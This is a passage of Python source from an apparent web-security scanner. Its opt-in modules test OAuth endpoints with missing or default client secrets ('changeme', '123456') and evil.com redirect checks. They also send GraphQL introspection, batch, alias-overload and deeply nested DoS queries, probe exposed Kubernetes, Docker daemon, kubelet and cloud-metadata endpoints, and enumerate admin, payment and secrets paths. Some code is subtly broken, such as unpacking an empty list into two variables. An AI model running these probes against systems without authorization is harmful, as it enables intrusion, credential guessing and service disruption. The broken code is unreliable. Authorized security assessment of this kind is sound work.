        url = f"{auth_endpoint}?{urllib.parse.urlencode(params)}"
        results.append(({"test": "implicit_flow", "url": url}, True))

        # Hybrid flow
        for rt in ["code token", "code id_token", "code token id_token"]:
            params = {**base_params, "response_type": rt}
            url = f"{auth_endpoint}?{urllib.parse.urlencode(params)}"
            results.append(({"test": "hybrid_flow", "response_type": rt, "url": url}, True))

        # Valid authorization code flow
        params = {**base_params, "response_type": "code"}
        url = f"{auth_endpoint}?{urllib.parse.urlencode(params)}"
        results.append(({"test": "code_flow_valid", "url": url}, False))

        return results

    def _test_client_credentials(self, ctx, client, token_endpoint: str) -> list[tuple[dict, bool]]:
        """Test client credentials flow issues."""
        results = []

        # Test without client_secret (public client impersonation)
        data = {
            "grant_type": "client_credentials",
            "client_id": "test_client",
            "scope": "openid profile",
        }
        results.append(({"test": "client_creds_no_secret", "data": data}, True))

        # Test with empty client_secret
        data = {
            "grant_type": "client_credentials",
            "client_id": "test_client",
            "client_secret": "",
            "scope": "openid profile",
        }
        results.append(({"test": "client_creds_empty_secret", "data": data}, True))

        # Test with common default secrets
        for secret in ["secret", "password", "client_secret", "changeme", "test", "123456"]:
            data = {
                "grant_type": "client_credentials",
                "client_id": "test_client",
                "client_secret": secret,
                "scope": "openid profile",
            }
            results.append(({"test": "client_creds_weak_secret", "secret": secret, "data": data}, True))

        return results

    async def run(self, ctx, client):
        if not _risky_enabled("oauth-attacks"):
            return ModuleOutput(status="skipped", details={"reason": "disabled"})

        evidence, findings = [], []

        # Discover OAuth endpoints
        endpoints = await self._discover_oauth_endpoints(ctx, client)

        if not endpoints:
            return ModuleOutput(status="completed", score=0,
                                details={"endpoints": 0, "message": "No OAuth/OIDC endpoints found"},
                                evidence=evidence, findings=findings)

        # Get known client_ids from parameter intel or use common ones
        client_ids = set()
        for row in ctx.db.list_parameter_intel(ctx.program_id, limit=200):
            name = str(row.get("name") or "").lower()
            if "client" in name and "id" in name:
                val = str(row.get("value") or "")
                if val:
                    client_ids.add(val)

        if not client_ids:
            client_ids = {"test", "client", "app", "web", "mobile", "api", "oauth_client"}

        for endpoint_info in endpoints:
            config = endpoint_info.get("config", {})
            auth_endpoint = config.get("authorization_endpoint")
            token_endpoint = config.get("token_endpoint")

            if not auth_endpoint:
                # Try common paths
                for path in ("/oauth/authorize", "/authorize", "/auth", "/login", "/connect/authorize"):
                    auth_endpoint = endpoint_info["url"].replace("/.well-known/oauth-authorization-server", "").replace("/.well-known/openid-configuration", "") + path
                    break

            if not token_endpoint:
                for path in ("/oauth/token", "/token", "/connect/token"):
                    token_endpoint = endpoint_info["url"].replace("/.well-known/oauth-authorization-server", "").replace("/.well-known/openid-configuration", "") + path
                    break

            for client_id in list(client_ids)[:10]:  # Limit clients
                # PKCE tests
                for test_info, is_vuln in self._test_pkce(ctx, client, auth_endpoint, client_id):
                    await self._probe_oauth_endpoint(ctx, client, evidence, findings, test_info, is_vuln)

                # Redirect URI tests
                for test_info, is_vuln in self._test_redirect_uri(ctx, client, auth_endpoint, client_id):
                    await self._probe_oauth_endpoint(ctx, client, evidence, findings, test_info, is_vuln)

                # State parameter tests
                for test_info, is_vuln in self._test_state_parameter(ctx, client, auth_endpoint, client_id):
                    await self._probe_oauth_endpoint(ctx, client, evidence, findings, test_info, is_vuln)

                # Scope escalation tests
                for test_info, is_vuln in self._test_scope_escalation(ctx, client, auth_endpoint, client_id):
                    await self._probe_oauth_endpoint(ctx, client, evidence, findings, test_info, is_vuln)

                # Implicit/hybrid flow tests
                for test_info, is_vuln in self._test_implicit_flow(ctx, client, auth_endpoint, client_id):
                    await self._probe_oauth_endpoint(ctx, client, evidence, findings, test_info, is_vuln)

                # Client credentials tests
                if token_endpoint:
                    for test_info, is_vuln in self._test_client_credentials(ctx, client, token_endpoint):
                        await self._probe_token_endpoint(ctx, client, evidence, findings, token_endpoint, test_info, is_vuln)

        return ModuleOutput(status="completed", score=30 if findings else 0,
                            details={"endpoints": len(endpoints), "clients_tested": len(client_ids)},
                            evidence=evidence, findings=findings)

    async def _probe_oauth_endpoint(self, ctx, client, evidence, findings, test_info: dict, is_vuln: bool):
        """Probe an OAuth authorization endpoint."""
        url = test_info.get("url")
        if not url:
            return

        try:
            r = await ctx.cached_get(client, url)
        except Exception:
            return

        body = r.text or ""
        body_lower = body.lower()

        # Check for vulnerability indicators
        hit = False
        if is_vuln:
            # For vulnerability tests, check if the server accepts the malicious input
            # Indicators: no error, redirect to our URI, token in response, etc.
            if r.status_code in (200, 302, 301):
                # Check for redirect to our malicious URI
                location = r.headers.get("location", "")
                if "evil.com" in location or test_info.get("redirect_uri", "") in location:
                    hit = True
                # Check for error messages indicating validation
                elif any(err in body_lower for err in ["invalid", "error", "unauthorized", "forbidden", "mismatch"]):
                    hit = False  # Server properly rejected
                else:
                    hit = True  # Server accepted without clear error

        evidence.append(_ev(
            url, f"oauth test {test_info.get('test')}", body[:2000],
            {"test": test_info.get("test"), "status": r.status_code,
             "details": {k: v for k, v in test_info.items() if k != "url"},
             "vulnerable": hit},
            "critical" if hit else "high" if is_vuln and r.status_code < 400 else "medium" if is_vuln else "info",
            90 if hit else 75 if is_vuln and r.status_code < 400 else 60 if is_vuln else 50,
            "oauth"))

        if hit:
            findings.append(_finding(
                f"OAuth flaw: {test_info.get('test').replace('_', ' ').title()}",
                f"OAuth endpoint {url} appears vulnerable to {test_info.get('test')}. "
                f"Server responded with HTTP {r.status_code} without proper validation.",
                "high" if "redirect" in test_info.get("test", "") or "pkce" in test_info.get("test", "") else "medium",
                85 if hit else 70, url, "345",
                "Implement strict OAuth parameter validation. Require PKCE S256, validate redirect_uri against "
                "pre-registered values, enforce unpredictable state, restrict scopes.",
                ["https://cwe.mitre.org/data/definitions/345.html"],
                len(evidence) - 1))

    async def _probe_token_endpoint(self, ctx, client, evidence, findings, token_endpoint: str, test_info: dict, is_vuln: bool):
        """Probe an OAuth token endpoint."""
        data = test_info.get("data", {})
        if not data:
            return

        try:
            r = await client.post(token_endpoint, data=data, timeout=10.0)
        except Exception:
            return

        body = r.text or ""
        body_lower = body.lower()

        hit = False
        if is_vuln and r.status_code == 200:
            # Check if we got a token
            if "access_token" in body_lower or "token_type" in body_lower:
                hit = True

        evidence.append(_ev(
            token_endpoint, f"oauth token test {test_info.get('test')}", body[:2000],
            {"test": test_info.get("test"), "status": r.status_code,
             "details": {k: v for k, v in test_info.items() if k != "data"},
             "vulnerable": hit},
            "critical" if hit else "high" if is_vuln and r.status_code < 400 else "medium" if is_vuln else "info",
            90 if hit else 75 if is_vuln and r.status_code < 400 else 60 if is_vuln else 50,
            "oauth"))

        if hit:
            findings.append(_finding(
                f"OAuth client credentials flaw: {test_info.get('test').replace('_', ' ').title()}",
                f"Token endpoint {token_endpoint} issued access token with {test_info.get('test')}.",
                "critical",
                95, token_endpoint, "798",
                "Use confidential clients with strong secrets. Implement client authentication. "
                "Rotate secrets regularly. Use mutual TLS for client authentication.",
                ["https://cwe.mitre.org/data/definitions/798.html"],
                len(evidence) - 1))


class GraphQLSchemaChecks(_Base):
    """Opt-in: GraphQL schema enumeration and introspection analysis.

    Performs full introspection query to enumerate types, queries, mutations,
    subscriptions, directives, and scalars. Analyzes schema for attack surface
    including batch attacks, alias overloading, directive abuse, and field
    complexity. Exports SDL for offline analysis.
    """

    rules = []

    _INTROSPECTION_QUERY = """
    {
      __schema {
        queryType { name }
        mutationType { name }
        subscriptionType { name }
        types {
          name
          kind
          description
          fields(includeDeprecated: true) {
            name
            description
            args {
              name
              description
              type { name kind ofType { name kind } }
              defaultValue
            }
            type { name kind ofType { name kind } }
            isDeprecated
            deprecationReason
          }
          inputFields {
            name
            description
            type { name kind ofType { name kind } }
            defaultValue
          }
          interfaces { name }
          enumValues { name description isDeprecated deprecationReason }
          possibleTypes { name }
        }
        directives {
          name
          description
          locations
          args {
            name
            description
            type { name kind ofType { name kind } }
            defaultValue
          }
        }
      }
    }
    """

    _BATCH_QUERY = """
    query BatchAttack {
      a: __typename
      b: __typename
      c: __typename
      d: __typename
      e: __typename
      f: __typename
      g: __typename
      h: __typename
      i: __typename
      j: __typename
    }
    """

    _ALIAS_QUERY = """
    query AliasOverload {
      f1: __typename
      f2: __typename
      f3: __typename
      f4: __typename
      f5: __typename
      f6: __typename
      f7: __typename
      f8: __typename
      f9: __typename
      f10: __typename
      f11: __typename
      f12: __typename
      f13: __typename
      f14: __typename
      f15: __typename
      f16: __typename
      f17: __typename
      f18: __typename
      f19: __typename
      f20: __typename
    }
    """

    _DEEP_QUERY = """
    query DeepQuery {
      a { b { c { d { e { f { g { h { i { j { k { l { m { n { o { p { q { r { s { t { u { v { w { x { y { z } } } } } } } } } } } } } } } } } } } } } } } }
    }
    """

    _DIRECTIVE_QUERY = """
    query DirectiveTest {
      field @include(if: true)
      field @skip(if: false)
      field @deprecated(reason: "test")
    }
    """

    def _get_endpoints(self, ctx) -> list[str]:
        """Get GraphQL endpoints from database and common paths."""
        endpoints = set()
        
        # From stored API endpoints
        for ep in ctx.db.list_api_endpoints(ctx.program_id):
            if "graphql" in str(ep.get("path", "")).lower():
                endpoints.add(ep["path"])
        
        # Common paths
        common_paths = [
            "/graphql", "/api/graphql", "/v1/graphql", "/v2/graphql",
            "/graphql/", "/api/v1/graphql", "/api/v2/graphql",
            "/gql", "/api/gql", "/query", "/api/query"
        ]
        for path in common_paths:
            endpoints.add(f"https://{ctx.asset}{path}")
        
        return list(endpoints)

    async def run(self, ctx, client):
        if not _risky_enabled("graphql-schema"):
            return ModuleOutput(status="skipped", details={"reason": "disabled"})

        evidence, findings = [], []
        endpoints = self._get_endpoints(ctx)

        for endpoint in endpoints:
            ep_evidence, ep_findings = await self._probe_endpoint(ctx, client, endpoint)
            evidence.extend(ep_evidence)
            findings.extend(ep_findings)

        return ModuleOutput(
            status="completed", score=15 if findings else 0,
            details={"endpoints_probed": len(endpoints), "findings": len(findings)},
            evidence=evidence, findings=findings)

    async def _probe_endpoint(self, ctx, client, endpoint: str) -> tuple[list, list]:
        evidence, findings = []

        # 1. Basic introspection
        r = await ctx.cached_get(client, endpoint, method="POST",
                                 json={"query": "{__schema{queryType{name}}}"})
        intro = "__schema" in (r.text or "") and "queryType" in (r.text or "")
        evidence.append(_ev(
            endpoint, "GraphQL introspection probe", (r.text or "")[:4000],
            {"status": r.status_code, "introspection": intro},
            "low" if intro else "info", 70 if intro else 50))

        if not intro:
            return evidence, findings

        # 2. Full schema introspection
        r = await ctx.cached_get(client, endpoint, method="POST",
                                 json={"query": self._INTROSPECTION_QUERY})
        if r.status_code == 200:
            schema_data = r.json() if r.headers.get("content-type", "").startswith("application/json") else {}
            schema = schema_data.get("data", {}).get("__schema", {})
            if schema:
                types = schema.get("types", [])
                queries = [f for t in types if t.get("name") == "Query" for f in t.get("fields", [])]
                mutations = [f for t in types if t.get("name") == "Mutation" for f in t.get("fields", [])]
                subscriptions = [f for t in types if t.get("name") == "Subscription" for f in t.get("fields", [])]
                directives = schema.get("directives", [])
                
                evidence.append(_ev(
                    endpoint, "GraphQL full introspection", json.dumps(schema)[:8000],
                    {"types": len(types), "queries": len(queries), "mutations": len(mutations),
                     "subscriptions": len(subscriptions), "directives": len(directives)},
                    "medium", 80))

                # Store schema in database
                ctx.db.add_api_graphql(0, self._sha(json.dumps(schema)), queries, mutations)

                # Check for sensitive types/fields
                sensitive_keywords = ("password", "secret", "token", "key", "credential",
                                     "ssn", "credit", "card", "pin", "auth", "session",
                                     "private", "internal", "admin", "debug", "token")
                for t in types:
                    for field in t.get("fields", []):
                        fname = (field.get("name") or "").lower()
                        if any(k in fname for k in sensitive_keywords):
                            findings.append(_finding(
                                f"Potentially sensitive GraphQL field: {t.get('name')}.{field.get('name')}",
                                "Field may expose sensitive data.", "medium", 55,
                                endpoint, "200",
                                "Review field permissions and implement field-level authorization.",
                                ["https://cwe.mitre.org/data/definitions/200.html"],
                                len(evidence) - 1))

        # 3. Batch attack test
        r = await ctx.cached_get(client, endpoint, method="POST",
                                 json={"query": self._BATCH_QUERY})
        batch_vuln = r.status_code == 200 and (r.text or "").count("__typename") > 5
        evidence.append(_ev(
            endpoint, "GraphQL batch attack test", (r.text or "")[:2000],
            {"status": r.status_code, "batch_vulnerable": batch_vuln},
            "high" if batch_vuln else "info", 80 if batch_vuln else 50))
        if batch_vuln:
            findings.append(_finding(
                "GraphQL batch query attack possible",
                "Multiple operations in single request may bypass rate limits.",
                "medium", 60, endpoint, "770",
                "Implement query batching limits and rate limiting per operation.",
                ["https://cwe.mitre.org/data/definitions/770.html"],
                len(evidence) - 1))

        # 4. Alias overloading test
        r = await ctx.cached_get(client, endpoint, method="POST",
                                 json={"query": self._ALIAS_QUERY})
        alias_vuln = r.status_code == 200 and (r.text or "").count("__typename") > 10
        evidence.append(_ev(
            endpoint, "GraphQL alias overloading test", (r.text or "")[:2000],
            {"status": r.status_code, "alias_vulnerable": alias_vuln},
            "medium" if alias_vuln else "info", 70 if alias_vuln else 50))
        if alias_vuln:
            findings.append(_finding(
                "GraphQL alias overloading possible",
                "Many aliases in single query may cause DoS via resolver exhaustion.",
                "low", 55, endpoint, "400",
                "Limit maximum aliases per query and implement query cost analysis.",
                ["https://cwe.mitre.org/data/definitions/400.html"],
                len(evidence) - 1))

        # 5. Deep query test
        r = await ctx.cached_get(client, endpoint, method="POST",
                                 json={"query": self._DEEP_QUERY})
        deep_vuln = r.status_code == 200
        evidence.append(_ev(
            endpoint, "GraphQL deep query test", (r.text or "")[:2000],
            {"status": r.status_code, "deep_query_vulnerable": deep_vuln},
            "high" if deep_vuln else "info", 85 if deep_vuln else 50))
        if deep_vuln:
            findings.append(_finding(
                "GraphQL deep nested query allowed (DoS risk)",
                "Excessively deep queries may cause stack exhaustion or DoS.",
                "high", 75, endpoint, "400",
                "Implement query depth limiting (max depth 5-10).",
                ["https://cwe.mitre.org/data/definitions/400.html"],
                len(evidence) - 1))

        # 6. Directive abuse test
        r = await ctx.cached_get(client, endpoint, method="POST",
                                 json={"query": self._DIRECTIVE_QUERY})
        directive_vuln = r.status_code == 200 and "error" not in (r.text or "").lower()
        evidence.append(_ev(
            endpoint, "GraphQL directive test", (r.text or "")[:2000],
            {"status": r.status_code, "directive_vulnerable": directive_vuln},
            "low" if directive_vuln else "info", 60 if directive_vuln else 50))
        if directive_vuln:
            findings.append(_finding(
                "GraphQL custom directives may be exposed",
                "Directives like @include/@skip/@deprecated working unexpectedly.",
                "info", 45, endpoint, "200",
                "Review custom directive implementations for authorization bypass.",
                ["https://cwe.mitre.org/data/definitions/200.html"],
                len(evidence) - 1))

        # 7. Field suggestion probe
        r = await ctx.cached_get(client, endpoint, method="POST",
                                 json={"query": "{ __kiloNoSuchField }"})
        sugg = "did you mean" in (r.text or "").lower()
        evidence.append(_ev(
            endpoint, "GraphQL field suggestion probe", (r.text or "")[:2000],
            {"status": r.status_code, "suggestion": sugg},
            "low" if sugg else "info", 60 if sugg else 50))
        if sugg:
            findings.append(_finding(
                "GraphQL field suggestions leak schema",
                "Invalid fields return 'did you mean' suggestions.", "low", 55,
                endpoint, "200", "Disable field suggestions in production.",
                ["https://cwe.mitre.org/data/definitions/200.html"],
                len(evidence) - 1))

        # 8. Query complexity analysis
        for query_text in [self._BATCH_QUERY, self._ALIAS_QUERY, self._DEEP_QUERY]:
            metrics = self._analyze_complexity(query_text)
            if metrics["complexity"] > 100:
                evidence.append(_ev(
                    endpoint, "GraphQL query complexity analysis",
                    query_text[:500], metrics, "medium", 70))

        return evidence, findings

    def _analyze_complexity(self, query: str) -> dict:
        """Analyze GraphQL query complexity."""
        depth = 0
        max_depth = 0
        fields = 0
        for char in query:
            if char == "{":
                depth += 1
                max_depth = max(max_depth, depth)
                fields += 1
            elif char == "}":
                depth = max(0, depth - 1)
        return {"depth": max_depth, "fields": fields,
                "complexity": fields * max(1, max_depth)}

    def _sha(self, data: str) -> str:
        import hashlib
        return hashlib.sha256(data.encode()).hexdigest()


class ApiTestingChecks(_Base):
    """Opt-in: run API security tests (IDOR, BOLA, rate limit, mass assignment, etc.) against discovered endpoints."""

    rules = []

    async def run(self, ctx, client):
        if not _risky_enabled("API_TESTING"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_API_TESTING=1"})

        engine = ApiTestingEngine.for_program(ctx.db, ctx.program_id, ctx.config)
        results = await engine.run_tests(kind="all", authorized=ctx.authorized)

        evidence, findings = [], []
        if results.get("status") == "skipped":
            return ModuleOutput(status="skipped",
                                details={"reason": results.get("reason")})

        for test in results.get("tests", []):
            if test.get("status") == "candidate":
                severity = test.get("severity", "medium")
                cwe = "200" if "information" in test.get("type", "").lower() else "668"
                evidence.append(_ev(
                    test.get("url", ""), f"API {test.get('type', '')} candidate",
                    json.dumps(test.get("details", {}))[:4000],
                    test.get("details", {}), severity, 70, "api"))
                findings.append(_finding(
                    f"API {test.get('type', '').upper()} candidate",
                    test.get("details", {}).get("reason", "Potential vulnerability"),
                    severity, 65, test.get("url", ""), cwe,
                    "Review API authorization and validation logic.",
                    [f"https://cwe.mitre.org/data/definitions/{cwe}.html"],
                    len(evidence) - 1))

        return ModuleOutput(status="completed", score=10 if findings else 0,
                            details={"candidates": results.get("candidate", 0),
                                     "tests_run": len(results.get("tests", []))},
                            evidence=evidence, findings=findings)


class ApiBolaChecks(_Base):
    """Opt-in: focused BOLA (Broken Object Level Authorization) and property-level auth testing."""

    rules = []

    async def run(self, ctx, client):
        if not _risky_enabled("API_BOLA"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_API_BOLA=1"})

        if not ctx.authorized:
            return ModuleOutput(status="skipped",
                                details={"reason": "explicit authorization required (--authorize)"})

        engine = ApiTestingEngine.for_program(ctx.db, ctx.program_id, ctx.config)
        results = await engine.run_tests(kind="bola", authorized=True)

        evidence, findings = [], []
        if results.get("status") == "skipped":
            return ModuleOutput(status="skipped",
                                details={"reason": results.get("reason")})

        for test in results.get("tests", []):
            if test.get("status") == "candidate":
                severity = test.get("severity", "high")
                evidence.append(_ev(
                    test.get("url", ""), "BOLA candidate",
                    json.dumps(test.get("details", {}))[:4000],
                    test.get("details", {}), severity, 80, "api"))
                findings.append(_finding(
                    "BOLA: Broken Object Level Authorization",
                    test.get("details", {}).get("reason", "Cross-identity object access confirmed"),
                    severity, 75, test.get("url", ""), "639",
                    "Implement proper object-level authorization checks. Validate user owns/has access to requested object.",
                    ["https://cwe.mitre.org/data/definitions/639.html"],
                    len(evidence) - 1))

        # Also test property-level authorization (mass assignment)
        mass_results = await engine.run_tests(kind="massassign", authorized=True)
        for test in mass_results.get("tests", []):
            if test.get("status") == "candidate":
                severity = test.get("severity", "medium")
                evidence.append(_ev(
                    test.get("url", ""), "Property-level auth candidate",
                    json.dumps(test.get("details", {}))[:4000],
                    test.get("details", {}), severity, 70, "api"))
                findings.append(_finding(
                    "Property-level authorization bypass (Mass Assignment)",
                    test.get("details", {}).get("reason", "Privileged fields accepted in request"),
                    severity, 65, test.get("url", ""), "915",
                    "Implement allowlist for updatable fields. Use DTOs/ViewModels to restrict mass assignment.",
                    ["https://cwe.mitre.org/data/definitions/915.html"],
                    len(evidence) - 1))

        return ModuleOutput(status="completed", score=20 if findings else 0,
                            details={"bola_candidates": results.get("candidate", 0),
                                     "mass_assign_candidates": mass_results.get("candidate", 0)},
                            evidence=evidence, findings=findings)


class CloudNativeChecks(_Base):
    """Opt-in: Kubernetes, Docker, and container registry exposure detection."""

    rules = []

    # Kubernetes API server endpoints
    K8S_ENDPOINTS = (
        "/api/v1", "/api/v1/nodes", "/api/v1/pods", "/api/v1/namespaces",
        "/api/v1/services", "/api/v1/secrets", "/api/v1/configmaps",
        "/api/v1/endpoints", "/api/v1/componentstatuses",
        "/apis/apps/v1/deployments", "/apis/apps/v1/statefulsets",
        "/apis/apps/v1/daemonsets", "/apis/batch/v1/jobs",
        "/apis/batch/v1/cronjobs", "/apis/rbac.authorization.k8s.io/v1/roles",
        "/apis/rbac.authorization.k8s.io/v1/rolebindings",
        "/metrics", "/healthz", "/readyz", "/livez",
        "/version", "/openapi/v2", "/openapi/v3",
    )

    # Docker daemon endpoints
    DOCKER_ENDPOINTS = (
        "/containers/json", "/images/json", "/version", "/info",
        "/networks", "/volumes", "/system/df", "/events",
        "/containers/create", "/exec", "/build", "/commit",
    )

    # Container registry endpoints
    REGISTRY_ENDPOINTS = (
        "/v2/", "/v2/_catalog", "/v2/_catalog?n=100",
        "/v2/library/ubuntu/tags/list", "/v2/library/alpine/tags/list",
        "/v2/nginx/tags/list", "/v2/postgres/tags/list",
    )

    # Kubelet endpoints
    KUBELET_ENDPOINTS = (
        "/pods", "/runningPods", "/metrics", "/metrics/cadvisor",
        "/spec", "/healthz", "/logs",
    )

    async def run(self, ctx, client):
        if not _risky_enabled("CLOUD_NATIVE"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_CLOUD_NATIVE=1"})

        base = f"https://{ctx.asset}/"
        evidence, findings = [], []

        # Test Kubernetes API server
        for ep in self.K8S_ENDPOINTS:
            await self._probe_endpoint(ctx, client, base, ep, "kubernetes", evidence, findings)

        # Test Docker daemon (usually on port 2375/2376)
        docker_base = f"http://{ctx.asset}:2375/"
        for ep in self.DOCKER_ENDPOINTS:
            await self._probe_endpoint(ctx, client, docker_base, ep, "docker", evidence, findings)

        # Test Docker daemon TLS (2376)
        docker_tls_base = f"https://{ctx.asset}:2376/"
        for ep in self.DOCKER_ENDPOINTS[:5]:  # Limited TLS test
            await self._probe_endpoint(ctx, client, docker_tls_base, ep, "docker-tls", evidence, findings)

        # Test container registries (common ports)
        registry_ports = [5000, 5001, 443, 8080, 8443]
        for port in registry_ports:
            registry_base = f"http://{ctx.asset}:{port}/"
            for ep in self.REGISTRY_ENDPOINTS[:3]:
                await self._probe_endpoint(ctx, client, registry_base, ep, "registry", evidence, findings)

        # Test Kubelet (port 10250/10255)
        kubelet_ports = [10250, 10255]
        for port in kubelet_ports:
            kubelet_base = f"https://{ctx.asset}:{port}/"
            for ep in self.KUBELET_ENDPOINTS[:3]:
                await self._probe_endpoint(ctx, client, kubelet_base, ep, "kubelet", evidence, findings)

        # Test common cloud metadata that might reveal container info
        cloud_endpoints = [
            "/metadata/instance/compute",
            "/computeMetadata/v1/instance",
            "/latest/meta-data/instance-id",
        ]
        for ep in cloud_endpoints:
            await self._probe_endpoint(ctx, client, base, ep, "cloud-metadata", evidence, findings)

        return ModuleOutput(status="completed", score=30 if findings else 0,
                            details={"probed": len(evidence), "findings": len(findings)},
                            evidence=evidence, findings=findings)

    async def _probe_endpoint(self, ctx, client, base, endpoint, service_type, evidence, findings):
        """Probe a single endpoint for exposure."""
        url = base.rstrip("/") + "/" + endpoint.lstrip("/")
        try:
            r = await ctx.cached_get(client, url)
        except Exception as exc:
            evidence.append(_ev(url, f"Cloud-native probe ({service_type})", str(exc)[:300],
                                {"service": service_type, "endpoint": endpoint, "error": str(exc)[:150]},
                                "info", 50))
            return

        body = r.text or ""
        headers = dict(r.headers)

        # Service-specific detection
        detected = False
        details = {"service": service_type, "endpoint": endpoint, "status": r.status_code}

        if service_type == "kubernetes":
            detected = (
                r.status_code == 200 and
                ("kubernetes" in body.lower() or
                 "apiVersion" in body or
                 ("kind" in body and "List" in body))
            )
            if "authorization" in body.lower() or "unauthorized" in body.lower():
                details["auth_required"] = True

        elif service_type in ("docker", "docker-tls"):
            detected = (
                r.status_code == 200 and
                ("containers" in body or "images" in body or
                 "docker" in body.lower() or
                 "ApiVersion" in body)
            )

        elif service_type == "registry":
            detected = (
                r.status_code == 200 and
                ("repositories" in body or "catalog" in body or
                 "Docker-Content-Digest" in headers or
                 "Docker-Distribution-Api-Version" in headers)
            )

        elif service_type == "kubelet":
            detected = (
                r.status_code == 200 and
                ("pods" in body or "kubelet" in body.lower() or
                 "containerStatuses" in body)
            )

        elif service_type == "cloud-metadata":
            detected = (
                r.status_code == 200 and
                ("instance" in body.lower() or "metadata" in body.lower() or
                 "compute" in body.lower())
            )

        severity = "high" if detected else "info"
        confidence = 80 if detected else 50

        evidence.append(_ev(url, f"Cloud-native probe ({service_type})", body[:2000],
                            details, severity, confidence))

        if detected:
            if service_type in ("kubernetes", "kubelet"):
                cwe = "200"
                title = f"Kubernetes API server exposed ({service_type})"
                desc = f"Kubernetes {service_type} API is accessible without authentication."
            elif service_type in ("docker", "docker-tls"):
                cwe = "200"
                title = f"Docker daemon exposed ({service_type})"
                desc = "Docker daemon API is accessible. This allows full container control."
            elif service_type == "registry":
                cwe = "200"
                title = f"Container registry exposed ({service_type})"
                desc = "Container registry API is accessible without authentication."
            else:
                cwe = "200"
                title = f"Cloud metadata endpoint exposed ({service_type})"
                desc = "Cloud metadata endpoint accessible, may reveal container/instance info."

            findings.append(_finding(
                title, desc, "critical" if service_type in ("kubernetes", "docker", "docker-tls") else "high",
                90, url, cwe,
                f"Restrict {service_type} API access. Require authentication. Use network policies.",
                ["https://cwe.mitre.org/data/definitions/200.html",
                 "https://kubernetes.io/docs/reference/access-authn-authz/authorization/",
                 "https://docs.docker.com/engine/security/"],
                len(evidence) - 1))


class CrownJewelChecks(_Base):
    """Opt-in: Crown jewel identification - high-value asset discovery."""

    rules = []

    # High-value path patterns
    CROWN_JEWEL_PATHS = {
        "admin_panel": [
            "/admin", "/admin/", "/administrator", "/administrator/",
            "/wp-admin", "/wp-admin/", "/backend", "/backend/",
            "/manage", "/manage/", "/console", "/console/",
            "/dashboard", "/dashboard/", "/panel", "/panel/",
            "/control", "/control/", "/cpanel", "/cpanel/",
            "/admin.php", "/admin/login", "/admin/dashboard",
            "/manager", "/manager/", "/superadmin", "/superadmin/",
        ],
        "payment_system": [
            "/payment", "/payment/", "/payments", "/payments/",
            "/billing", "/billing/", "/invoice", "/invoice/",
            "/checkout", "/checkout/", "/cart", "/cart/",
            "/stripe", "/paypal", "/braintree", "/adyen",
            "/transaction", "/transaction/", "/order", "/order/",
            "/subscription", "/subscription/", "/pricing", "/pricing/",
        ],
        "database_exposure": [
            "/phpmyadmin", "/phpmyadmin/", "/pma", "/pma/",
            "/adminer", "/adminer/", "/sqlbuddy", "/sqlbuddy/",
            "/mysql", "/mysql/", "/postgres", "/postgres/",
            "/mongodb", "/mongodb/", "/redis", "/redis/",
            "/db", "/db/", "/database", "/database/",
            "/query", "/query/", "/sql", "/sql/",
        ],
        "api_gateway": [
            "/api", "/api/", "/v1", "/v1/", "/v2", "/v2/",
            "/graphql", "/graphql/", "/rest", "/rest/",
            "/swagger", "/swagger/", "/openapi", "/openapi/",
            "/docs", "/docs/", "/api-docs", "/api-docs/",
            "/gateway", "/gateway/", "/proxy", "/proxy/",
        ],
        "ci_cd": [
            "/jenkins", "/jenkins/", "/gitlab", "/gitlab/",
            "/github", "/github/", "/bitbucket", "/bitbucket/",
            "/ci", "/ci/", "/cd", "/cd/", "/build", "/build/",
            "/deploy", "/deploy/", "/pipeline", "/pipeline/",
            "/artifacts", "/artifacts/", "/registry", "/registry/",
        ],
        "secrets_management": [
            "/vault", "/vault/", "/secrets", "/secrets/",
            "/config", "/config/", "/credentials", "/credentials/",
            "/keys", "/keys/", "/certs", "/certs/",
            "/ssh", "/ssh/", "/tls", "/tls/",
        ],
        "internal_tools": [
            "/internal", "/internal/", "/tools", "/tools/",
            "/debug", "/debug/", "/actuator", "/actuator/",
            "/health", "/health/", "/metrics", "/metrics/",
            "/status", "/status/", "/info", "/info/",
            "/env", "/env/", "/config", "/config/",
        ],
        "customer_data": [
            "/customers", "/customers/", "/users", "/users/",
            "/accounts", "/accounts/", "/profiles", "/profiles/",
            "/pii", "/pii/", "/gdpr", "/gdpr/",
            "/export", "/export/", "/reports", "/reports/",
            "/analytics", "/analytics/", "/tracking", "/tracking/",
        ],
    }

    async def run(self, ctx, client):
        if not _risky_enabled("CROWN_JEWEL"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_CROWN_JEWEL=1"})

        base = f"https://{ctx.asset}/"
        evidence, findings = []

        # Also check discovered assets from DB
        assets = ctx.db.list_targets(ctx.program_id, limit=200)
        asset_values = [a["value"] for a in assets if a.get("value")]

        # Test each asset
        for asset in asset_values[:50]:  # Limit to 50 assets
            asset_base = f"https://{asset}/"
            for category, paths in self.CROWN_JEWEL_PATHS.items():
                for path in paths[:10]:  # Limit paths per category
                    await self._probe_path(ctx, client, asset_base, path, category, evidence, findings)

        # Also test main asset
        for category, paths in self.CROWN_JEWEL_PATHS.items():
            for path in paths[:15]:  # More paths for main asset
                await self._probe_path(ctx, client, base, path, category, evidence, findings)

        return ModuleOutput(status="completed", score=25 if findings else 0,
                            details={"probed": len(evidence), "findings": len(findings)},
                            evidence=evidence, findings=findings)

    async def _probe_path(self, ctx, client, base, path, category, evidence, findings):
        """Probe a single path for crown jewel exposure."""
        url = base.rstrip("/") + "/" + path.lstrip("/")
        try:
            r = await ctx.cached_get(client, url)
        except Exception as exc:
            evidence.append(_ev(url, f"Crown jewel probe ({category})", str(exc)[:300],
                                {"category": category, "path": path, "error": str(exc)[:150]},
                                "info", 50))
            return

        body = r.text or ""
        detected = False

        # Category-specific detection
        if r.status_code == 200:
            if category == "admin_panel":
                detected = any(kw in body.lower() for kw in [
                    "login", "password", "username", "admin", "dashboard",
                    "logout", "sign in", "sign out", "administration"
                ])
            elif category == "payment_system":
                detected = any(kw in body.lower() for kw in [
                    "payment", "billing", "invoice", "checkout", "card",
                    "stripe", "paypal", "transaction", "subscription"
                ])
            elif category == "database_exposure":
                detected = any(kw in body.lower() for kw in [
                    "database", "table", "query", "sql", "phpmyadmin",
                    "adminer", "mysql", "postgresql", "mongodb"
                ])
